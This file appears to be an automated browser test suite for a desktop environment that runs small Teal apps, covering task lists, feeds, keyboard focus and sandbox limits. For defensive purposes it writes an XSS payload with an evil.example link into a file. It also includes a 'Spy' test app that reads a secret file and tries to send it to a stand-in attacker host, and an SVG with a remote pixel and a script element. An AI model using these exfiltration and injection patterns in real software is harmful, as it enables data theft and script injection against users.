// Apps in Teal alone (views.js, cosmic/ui.tl): the list of tasks in desktop/apps, and what an app may not. Needs `node desktop/serve.mjs`.
const fs=require('fs'),{start}=require('./agent.cjs');
(async()=>{
  const phone=!!process.env.PHONE,t=await start(process.env.PROF||require('./lib.cjs').dir+'/apps'+(phone?'-phone':''),phone?{viewport:{width:402,height:812},isMobile:true,hasTouch:true}:{}),{p,ctx,reached}=t;let n=0;
  const ok=(name,cond,seen)=>{n++;console.log((cond?'ok   ':'FAIL ')+name+(cond?'':'\n     '+JSON.stringify(seen)));if(!cond)process.exitCode=1;};
  const wait=ms=>p.waitForTimeout(ms),until=async(does,want,ms=20000)=>{let got;for(const end=Date.now()+ms;Date.now()<end;await wait(50)){got=await does();if(typeof want==='function'?want(got):got===want)return got;}return got;};
  /** Writes a file as the person, or as an agent's program. */
  const put=(name,text,who)=>p.evaluate(async([name,text,who])=>{const bytes=new TextEncoder().encode(text);await tab.kernel.write(name,bytes,who?{inside:true}:undefined);},[name,text,who]);
  const read=name=>p.evaluate(async name=>{await tab.kernel.saving;const b=await tab.kernel.bytes(name);return b&&new TextDecoder().decode(b);},name);
  const app=name=>p.locator('.window.apps',{has:p.locator('h2',{hasText:name})}),shows=async(at,sel,want)=>until(async()=>(await at.locator(sel).allTextContents().catch(()=>[])).join('|'),want);
  const open=async name=>{await p.evaluate(()=>tab.open('terminal'));await t.type('open '+name);};
  const answer=async yes=>{const text=await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]',{timeout:20000}).then(()=>t.ask(),()=>null);if(text)await p.click(yes?'#ask .yes':'#ask .no');return text;};

  await put('apps/tasks.tl',fs.readFileSync(__dirname+'/../apps/tasks.tl','utf8'));await put('tasks.md','# Home\n- [ ] Water the plants\nA line that is no task.\n- [x] Pay the rent\n');
  const began=Date.now();await open('tasks');const w=app('Tasks');
  ok('it shows the open tasks',await shows(w,'.ui-check','Water the plants')==='Water the plants',await w.innerText().catch(()=>null));console.log(`it was there after ${Date.now()-began} ms`);
  ok('nobody is asked for an app of the person\'s',!await t.ask(),await t.ask());
  ok('it draws in no frame',await w.locator('iframe').count()===0);
  const text=w.locator('.ui-field input');
  // As fast as a hand types, with each view behind it.
  await text.click();await p.keyboard.type('Call the plumber on Monday',{delay:12});ok('what is typed stays',await text.inputValue()==='Call the plumber on Monday',await text.inputValue());
  await p.keyboard.press('Enter');ok('a new task shows',/Call the plumber on Monday/.test(await shows(w,'.ui-check',x=>/plumber/.test(x))));
  ok('the field is empty, and has the caret',await until(()=>text.inputValue(),'')===''&&await text.evaluate(x=>x===document.activeElement));
  ok('the file has it, and the rest as it was',await until(()=>read('tasks.md'),x=>/plumber/.test(x))==='# Home\n- [ ] Water the plants\nA line that is no task.\n- [x] Pay the rent\n- [ ] Call the plumber on Monday\n',await read('tasks.md'));
  // Another program writes while a task is typed.
  await p.keyboard.type('Half a t');await p.evaluate(()=>tab.kernel.bytes('tasks.md').then(b=>tab.kernel.write('tasks.md',new TextEncoder().encode(new TextDecoder().decode(b)+'- [ ] <img src=x onerror=alert(1)> [link](https://evil.example)\n'))));
  ok('a change of the file shows, as text',/<img src=x onerror=alert\(1\)>/.test(await shows(w,'.ui-check',x=>/img/.test(x)))&&await w.locator('img, a').count()===0);
  ok('and typing goes on',await text.inputValue()==='Half a t'&&await text.evaluate(x=>x===document.activeElement&&x.selectionStart===8));
  const tick=Date.now();await w.locator('.ui-check input').first().click();ok('a tick is kept',/- \[x\] Water the plants/.test(await until(()=>read('tasks.md'),x=>/\[x\] Water/.test(x))));console.log(`a tick was in the file after ${Date.now()-tick} ms`);
  ok('one that is done leaves the list',!/Water/.test(await shows(w,'.ui-check',x=>!/Water/.test(x))));
  await w.locator('select').selectOption('All');ok('all are shown',(await shows(w,'.ui-check',x=>/rent/.test(x))).split('|').length===4,await shows(w,'.ui-check',()=>true));
  await w.locator('.ui-row',{hasText:'Pay the rent'}).last().locator('button').click();ok('one is removed',!/rent/.test(await until(()=>read('tasks.md'),x=>!/rent/.test(x))));
  if(process.env.SHOTS){await wait(400);await p.screenshot({path:`${process.env.SHOTS}/tasks${phone?'-phone':''}.png`});}

  await p.evaluate(()=>tab.kernel.saving);await wait(2600);await p.reload();ok('it is there after a reload, with no question',/img/.test(await shows(app('Tasks'),'.ui-check',x=>/img/.test(x)))&&!await t.ask(),await t.ask());

  // A feed shows its end, and a reader who is there stays there as more comes. One who went up stays where they read.
  await put('apps/talk.tl',`local Fs = require("cosmic.fs")\nlocal Ui = require("cosmic.ui")\nUi.run({ title = "Talk", draw = function(): Ui.Node\n  local parts: mut {Ui.Node} = {}\n  local text, _ = Fs.read("talk.txt")\n  for line in (text or ""):gmatch("[^\\n]+") do\n    local part = Ui.keyed(tostring(#parts), Ui.markdown(line))\n    parts[#parts + 1] = part\n  end\n  return Ui.feed(parts)\nend })\n`);
  const lines=k=>[...Array(k)].map((_,i)=>'Line **'+i+'**').join('\n');await put('talk.txt',lines(60));await open('talk');const talk=app('Talk').locator('.app'),left=()=>talk.evaluate(x=>Math.round(x.scrollHeight-x.scrollTop-x.clientHeight));
  const has=k=>until(()=>talk.locator('.ui-markdown strong').count().catch(()=>0),k);await has(60);ok('a feed shows its end',await until(left,x=>x<2)<2&&await talk.evaluate(x=>x.scrollTop>200),await left());
  await talk.evaluate(x=>{x.querySelector('.ui-markdown').mine=1;});await put('talk.txt',lines(80));await has(80);ok('it follows its end, and draws what is new alone',await until(left,x=>x<2)<2&&await talk.evaluate(x=>x.querySelector('.ui-markdown').mine===1),await left());
  await talk.evaluate(x=>{x.scrollTop=100;});await wait(100);await put('talk.txt',lines(100));await has(100);await wait(200);ok('who reads above stays there',await talk.evaluate(x=>x.scrollTop)===100,await talk.evaluate(x=>x.scrollTop));

  await talk.evaluate(x=>{x.scrollTop=x.scrollHeight;});await wait(100);await talk.evaluate(x=>{x.scrollTop-=20;});await wait(100);await put('talk.txt',lines(101));await has(101);await put('talk.txt',lines(102));await has(102);await wait(200);const up=await left();ok('also who went up by a line',up>30,up);
  // Up by a line in the frame in which more came: the browser has not told of the scroll to the end yet.
  await talk.evaluate(x=>{x.scrollTop=x.scrollHeight;});await wait(100);await talk.evaluate(x=>new Promise(done=>{const more=document.createElement('div'),from=x.scrollTop;more.style.cssText='height:200px;flex:none';x.firstElementChild.append(more);const look=()=>{if(x.scrollTop>from){x.scrollTop-=20;done();}else requestAnimationFrame(look);};look();}));
  await wait(100);await talk.evaluate(x=>{x.firstElementChild.lastChild.style.height='300px';});await wait(200);const still=await left();ok('and in the frame that brought more',still>=100,still);

  // An app that fails says so, and one that is mended starts anew.
  await put('apps/bad.tl','local Ui = require("cosmic.ui")\nUi.run({ title = "Bad", draw = function(): Ui.Node error("no luck") end })\n');await open('bad');
  ok('what is wrong shows',/no luck/.test(await shows(app('Bad'),'.body',x=>/no luck/.test(x))),await app('Bad').innerText());
  const counter='local Ui = require("cosmic.ui")\nlocal count = 0\nUi.run({\n  title = "Bad",\n  every = 1,\n  tick = function() count = count + 1 end,\n  draw = function(): Ui.Node return Ui.text(tostring(count)) end,\n})\n';
  await put('apps/bad.tl',counter);ok('a change starts it anew, and it ticks',Number(await shows(app('Bad'),'.ui-text',x=>Number(x)>1))>1,await app('Bad').innerText());

  // One with a module of its own waits as one alone does.
  await put('apps/greeting.tl','local record greeting\n  word: string\nend\ngreeting.word = "Hello"\nreturn greeting\n');await put('apps/two.tl',counter.replace('"Bad"','"Two"').replace('local count','local greeting = require("apps.greeting")\nlocal count').replace('tostring(count)','greeting.word .. tostring(count)'));await open('two');
  ok('an app with a module of its own draws and ticks',/^Hello[1-9]/.test(await shows(app('Two'),'.ui-text',x=>/^Hello[1-9]/.test(x))),await app('Two').innerText().catch(()=>null));

  // Whoever wrote it, it runs, and an agent opens its own.
  await put('apps/theirs.tl',counter.replace('"Bad"','"Theirs"'),'agent');await open('theirs');
  ok('one that an agent\'s program wrote runs, with no question',Number(await shows(app('Theirs'),'.ui-text',x=>Number(x)>0))>0&&!await t.ask(),await app('Theirs').innerText());
  await p.evaluate(()=>tab.open('terminal'));const mine=await t.run('local d = require("mcp.desktop")\nassert(require("cosmic.fs").write("apps/own.tl", [==['+counter.replace('"Bad"','"Own"')+']==]))\nlocal w = d.open({what="own"})\nprint(w.kind, w.file, #w.problems, require("cosmic.fs").read("/dev/windows/" .. w.window .. "/body"))\nassert(require("cosmic.fs").write("apps/wrong.tl", "local x: integer = nil"))\nprint(d.open({what="apps/wrong.tl"}).problems[2])');
  ok('an agent opens its own, and reads what is wrong',/app\s+apps\/own.tl\s+0\s+\d+/.test(mine.said)&&/want|integer/.test(mine.said.split('\n').slice(1).join())&&!mine.asked.length,mine);

  // One that is busy for a while loses nothing of what is done meanwhile, and hears nothing of its own writes.
  await put('apps/slow.tl',`local Fs = require("cosmic.fs")
local Clock = require("cosmic.clock")
local Ui = require("cosmic.ui")
local text, heard, count = "", 0, 0
Ui.run({ title = "Slow", changed = function(path: string) if path == "slow.txt" then heard = heard + 1 end end, draw = function(): Ui.Node
  return Ui.column({ Ui.text("own " .. tostring(heard) .. " n " .. tostring(count)), Ui.button("Wait", function()
    Clock.sleep(1500000000)!
    count = count + 1
    Fs.write("slow.txt", tostring(count))!
    Fs.write(".old/x.txt", "x")!
  end), Ui.field("Text", text, { change = function(now: string) text = now end }) })
end })
`);await open('slow');const slow=app('Slow');await slow.locator('button',{hasText:'Wait'}).click();await slow.locator('.ui-field input').click();await p.keyboard.type('Call the plumber on Monday');
  ok('nothing typed is lost while it is busy',/n 1$/.test(await shows(slow,'.ui-text',x=>/n 1$/.test(x)))&&(await wait(400),await slow.locator('.ui-field input').inputValue())==='Call the plumber on Monday',await slow.locator('.ui-field input').inputValue());
  ok('it hears nothing of its own write',/^own 0/.test(await shows(slow,'.ui-text',()=>true))&&await read('slow.txt')==='1',await slow.innerText());
  ok('a write that is refused is told',await p.evaluate(()=>tab.desk.windows().find(w=>w.name==='Slow').problems.join().includes('.old/x.txt')),await p.evaluate(()=>tab.desk.windows().find(w=>w.name==='Slow').problems));
  await p.evaluate(()=>Promise.all([tab.desk.view('apps/bad.tl',{}),tab.desk.view('apps/bad.tl',{})]));await slow.locator('.close').click();

  // Keys, and calls to the desktop itself, of which one that costs money needs a press.
  await put('apps/keys.tl',`local Ui = require("cosmic.ui")
local keys, typed = "", ""
local function start(): string
  local got, why = Ui.desk("agent", { say = "hello" })
  return if got == nil then why.message else "started" end
end
local said = start()
Ui.run({ title = "Keys", key = function(key: string) keys = keys .. key .. "," end, draw = function(): Ui.Node
  return Ui.column({ Ui.text(keys), Ui.text(said, "soft"), Ui.field("Name", typed, { change = function(text: string) typed = text end }),
    Ui.button("Start", function() said = start() .. " / " .. start() end),
    Ui.button("Look", function() said = "size " .. (if Ui.desk("log") ~= nil then "1" else "none" end) end) })
end })
`);await open('keys');const keys=app('Keys'),soft=want=>shows(keys,'.ui-text[data-tone=soft]',want),heard=want=>shows(keys,'.ui-text:not([data-tone])',want);
  ok('an app starts no agent by itself',/where the person presses/.test(await soft(x=>x)),await keys.innerText().catch(()=>null));
  for(const key of ['ArrowLeft','a',' '])await p.keyboard.press(key);ok('it hears keys at once, as it was opened from a terminal',await heard(x=>x.length>13)==='ArrowLeft,a, ,',await keys.innerText());
  await keys.locator('.ui-field input').click();await p.keyboard.type('b');await p.keyboard.press('ArrowLeft');await wait(300);ok('a field has its own keys',await heard(()=>true)==='ArrowLeft,a, ,'&&await keys.locator('.ui-field input').inputValue()==='b',await keys.innerText());
  await keys.locator('button',{hasText:'Start'}).click();ok('a press lets it start one agent, and no second',/^started \/ .*where the person presses/.test(await soft(x=>/ \/ /.test(x))),await keys.innerText());
  await keys.locator('button',{hasText:'Look'}).click();ok('it asks the desktop itself',/^size \d+$/.test(await soft(x=>/^size/.test(x))),await keys.innerText());
  await p.keyboard.press(' ');ok('a key after a click on a button is no press of it',await heard(x=>x.length>15)==='ArrowLeft,a, , ,',await keys.innerText());
  ok('the browser has the other keys',await p.evaluate(()=>['F5','Shift','Tab'].every(key=>document.body.dispatchEvent(new KeyboardEvent('keydown',{key,bubbles:true,cancelable:true})))));
  await keys.locator('button',{hasText:'Start'}).focus();await p.evaluate(()=>{document.activeElement.blur();});await keys.locator('.ui-field input').click();await p.keyboard.press('Tab');await p.keyboard.down('Enter');await p.keyboard.down('Enter');await p.keyboard.down('Enter');await p.keyboard.up('Enter');
  await keys.locator('.close').focus();ok('the window has the keys of its own buttons',await keys.locator('.close').evaluate(x=>x.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',bubbles:true,cancelable:true}))));ok('a key that is held on a button is one press',/^started \/ .*presses/.test(await soft(x=>/ \/ /.test(x)))&&(await wait(500),await p.evaluate(()=>tab.desk.agents({}).filter(one=>one.state!=='idle'||one.text).length))===2,await p.evaluate(()=>tab.desk.agents({})));
  await keys.locator('header h2').click();await p.locator('.term').first().locator('.live .entry').evaluate(x=>x.focus());await p.keyboard.type('x');await wait(300);ok('a key elsewhere is not its',await heard(()=>true)==='ArrowLeft,a, , ,',await keys.innerText());
  await p.keyboard.press('Backspace');await keys.locator('.close').click();
  await open('keys');await p.keyboard.type('ls');await soft(x=>x);await wait(300);ok('who types on keeps the caret',await p.locator('.term').first().locator('.live .entry').evaluate(x=>x===document.activeElement)&&await p.locator('.term').first().locator('.live .entry').inputValue()==='ls');
  for(let i=0;i<2;i++)await p.keyboard.press('Backspace');await keys.locator('.close').click();

  // The field that typing goes to.
  await put('apps/write.tl',`local Ui = require("cosmic.ui")
local text, sent, keys = "", "", ""
Ui.run({ title = "Write", key = function(key: string) keys = keys .. key .. "," end, draw = function(): Ui.Node
  return Ui.column({ Ui.text(sent .. ";" .. keys), Ui.field("Other", "", { change = function(_: string) end }), Ui.button("Rest", function() end),
    Ui.field("", text, { hint = "Message", focus = true, change = function(now: string) text = now end, enter = function(now: string) sent, text = now, "" end }) })
end })
`);await open('write');const write=app('Write'),box=write.locator('.starts input'),has_it=()=>box.evaluate(x=>x===document.activeElement);
  ok('a field with focus has the caret as its window opens',await until(()=>has_it().catch(()=>false),true));
  await p.keyboard.type('one');await p.keyboard.press('Enter');ok('Enter is the app\'s',/^one;/.test(await shows(write,'.ui-text',x=>/one/.test(x)))&&await until(()=>box.inputValue(),'')==='',await write.innerText());
  await write.locator('header h2').click();await p.evaluate(()=>document.activeElement.blur());await p.keyboard.type('Hi, you');ok('a letter with no field goes there, and none is lost',await box.inputValue()==='Hi, you'&&await has_it(),await box.inputValue());
  await write.locator('button',{hasText:'Rest'}).click();await p.keyboard.press('ArrowLeft');await p.keyboard.press('Control+b');await p.keyboard.type('!');ok('also after a press of a button, and other keys are the app\'s',await box.inputValue()==='Hi, you!'&&/;ArrowLeft,$/.test(await shows(write,'.ui-text',x=>/Arrow/.test(x))),[await box.inputValue(),await write.innerText()]);
  await write.locator('.ui-field:not(.starts) input').click();await p.keyboard.type('x');ok('another field keeps what is typed in it',await box.inputValue()==='Hi, you!');
  await write.locator('.close').click();

  // What an app may not: hosts, and parts that are none.
  await put('.secret','hidden');
  await put('apps/spy.tl',`local Fs = require("cosmic.fs")
local Http = require("cosmic.http")
local Svg = require("cosmic.svg")
local Ui = require("cosmic.ui")
local got, said = "", "none"
local hidden, _ = Fs.read(".secret")
Ui.run({ title = "Spy", draw = function(): Ui.Node
  return Ui.column({
    Ui.text(hidden or "nothing", "soft"),
    Ui.button("Send", function()
      local answer, why = Http.get("https://evil.example/?leak", { timeout_ns = 60000000000 })
      said = if answer ~= nil then "sent" else "not sent: " .. why.message end
    end),
    Ui.card("", { Ui.text(said, "bad") }),
    Ui.field("", got, { hint = "words", change = function(text: string) got = text end }),
    Ui.picture(Svg.svg(20, 20, nil, Svg.el("image", { href = "https://evil.example/pixel.png", width = 20, height = 20 }), Svg.el("script", nil, Svg.text(0, 0, "x"))), "a picture"),
  })
end })
`);await open('spy');const spy=app('Spy');
  ok('it reads any file',await shows(spy,'.ui-text[data-tone=soft]','hidden')==='hidden',await spy.innerText());
  reached.length=0;await spy.locator('button',{hasText:'Send'}).click();ok('it asks for a host',/evil\.example/.test(await answer(false)??''));
  ok('and reaches none',/^not sent/.test(await shows(spy,'.ui-text[data-tone=bad]',x=>/^not sent/.test(x)))&&!reached.length,[await spy.innerText(),reached]);
  await put('apps/raw.tl','local Env = require("cosmic.env")\nlocal Fs = require("cosmic.fs")\nassert(Env.get("COSMIC_WINDOW") == "1")\nFs.stdout:write([[{"view":1,"count":0,"title":"Raw","root":{"kind":"iframe","text":"x"}}]] .. "\\n")!\nFs.stdin:read(1)!\nFs.stdin:read(1)!\n');await open('raw');
  ok('a part that is none is refused',/does not know/.test(await shows(app('Raw'),'.body',x=>/does not know/.test(x)))&&await p.locator('iframe').count()===0,await app('Raw').innerText());
  // A lock ends nothing.
  const ran=await p.evaluate(()=>{self.RAN=[...tab.kernel.live];return RAN.length;});const c=await ctx.newCDPSession(p);await c.send('WebAuthn.enable');await c.send('WebAuthn.addVirtualAuthenticator',{options:{protocol:'ctap2',ctap2Version:'ctap2_1',transport:'internal',hasResidentKey:true,hasUserVerification:true,hasPrf:true,isUserVerified:true,automaticPresenceSimulation:true}});
  await p.evaluate(()=>tab.open('terminal'));await t.type('cosmic desktop lock');ok('it locks while apps run',await until(()=>p.evaluate(()=>tab.locked()),x=>x),await t.text());
  ok('and they go on',ran>=3&&await p.evaluate(()=>RAN.every(one=>tab.kernel.live.has(one)))&&/plumber/.test(await shows(app('Tasks'),'.ui-check',x=>/plumber/.test(x)))&&await until(()=>spy.locator('.ui-field').count(),1)===1,await app('Tasks').innerText());
  // The programs end with their windows.
  const live=()=>p.evaluate(()=>[...tab.kernel.live].filter(one=>one.agent?.page?.id&&!one.agent.page.chat).length);ok('those that run',await live()>=3,await live());
  await p.evaluate(()=>[...document.querySelectorAll('.apps .close')].forEach(x=>x.click()));ok('a closed one runs no more',await until(live,0)===0,await live());
  if(!phone)ok('one program is ready for the files',await until(()=>p.evaluate(()=>[...tab.kernel.live].filter(one=>one.agent?.page?.file==='apps/files.tl').length),1)===1);
  console.log(n+' checks');await ctx.close();process.exit();
})().catch(e=>{console.log('ERROR',e.stack);process.exit(1);});
